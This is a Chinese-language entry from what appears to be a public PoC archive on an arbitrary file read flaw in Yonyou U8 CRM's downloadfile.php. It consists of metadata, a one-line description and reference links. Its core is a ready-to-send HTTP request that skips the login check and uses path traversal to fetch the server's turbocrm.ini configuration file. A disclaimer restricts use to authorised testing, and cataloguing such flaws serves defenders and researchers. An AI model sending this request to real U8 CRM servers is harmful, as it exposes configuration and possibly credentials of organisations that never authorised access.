---
title: 用友U8CRM downloadfile 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 用友
product: 用友U8+
published: '2024-02-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/aba34544-834e-4fc0-976a-2c031572f8da
biupoc_url: https://poc.biu.life/ti/nSF6qBYxdRNNwCM0vAGOPnC_qeeF5bDaSspt_fglZcXyrhwsAEUwuhp458q-HQ1GwcD6b1asDpeUmwIbEkD9t_GKXbamdoNRS_sgwg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdownloadfile.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2723777.html
- https://cn-sec.com/archives/2710751.html
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://juejin.cn/post/7317878585943228468
- https://blog.csdn.net/WuYSec/article/details/139678928
- https://www.ddpoc.com/poc/DVB-2023-4918.html
- https://www.secevery.com/toBugInfo?id=1801481848279441410
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
---

# 用友U8CRM downloadfile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nSF6qBYxdRNNwCM0vAGOPnC_qeeF5bDaSspt_fglZcXyrhwsAEUwuhp458q-HQ1GwcD6b1asDpeUmwIbEkD9t_GKXbamdoNRS_sgwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：用友U8+
- **收录日期**：2024-02-21
- **PoC 状态**：Public

## 描述

用友U8CRM downloadfile.php存在文件读取漏洞，攻击者可利用此漏洞获取服务器敏感信息

## PoC

```http
GET /pub/downloadfile.php?DontCheckLogin=1&url=/datacache/../../../tsvr/turbocrm.ini HTTP/1.1
```

独立文件：[`pocs/2024/2024_用友u8crm-downloadfile-任意文件读取漏洞.http`](../../pocs/2024/2024_用友u8crm-downloadfile-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/aba34544-834e-4fc0-976a-2c031572f8da
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdownloadfile.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2723777.html
- https://cn-sec.com/archives/2710751.html
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://juejin.cn/post/7317878585943228468
- https://blog.csdn.net/WuYSec/article/details/139678928
- https://www.ddpoc.com/poc/DVB-2023-4918.html
- https://www.secevery.com/toBugInfo?id=1801481848279441410
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
